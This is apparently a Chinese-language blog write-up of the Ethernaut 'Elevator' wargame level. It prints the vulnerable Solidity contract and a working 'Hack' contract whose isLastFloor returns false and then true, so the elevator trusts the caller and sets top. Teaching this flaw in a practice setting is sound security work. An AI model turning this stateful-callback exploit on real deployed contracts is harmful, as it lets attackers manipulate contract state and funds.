---
title: "Ethernaut 11 · Elevator"
status: "published"
publishedAt: "2023-01-10T12:00:00+08:00"
summary: "从电梯的接口调用思考外部返回值是否可信。"
category: "Ethernaut"
seriesOrder: 11
tags: ["Ethernaut", "合约安全", "外部调用", "合约接口"]
---

![文章封面](./images/photo-af751958ee59.webp)

这个题是要将top改为ture，因为电梯不会让你到达顶楼

看这个题，要将top改为ture，就需要调用goto()函数，isLastFloor()函数第一次判断要为false，第二次判断要为ture。但是Buliding是个接口，所以我们就需要实现这个接口，完成我们的判断

```solidity
pragma solidity ^0.8.0;

interface Building {
  function isLastFloor(uint) external returns (bool);
}

contract Elevator {
  bool public top;
  uint public floor;

  function goTo(uint _floor) public {
    Building building = Building(msg.sender);

    if (! building.isLastFloor(_floor)) {
      floor = _floor;
      top = building.isLastFloor(floor);
    }
  }
}
```

解体代码如下

```solidity
contract Hack is Building{
    Elevator public el = Elevator(0x0796C7a64561AaB1e5346B551d7f9865b66f8B58);
    bool public switchFlipped =  false;

    function hack() public {
        el.goTo(1);
    }

    function isLastFloor(uint)  public returns (bool) {
        // first call
      if (! switchFlipped) {
        switchFlipped = true;
        return false;
        // second call
      } else {
        switchFlipped = false;
        return true;
      }
    }
}
```

![Ethernaut 11 · Elevator · 图 1](./images/figure-01.png)
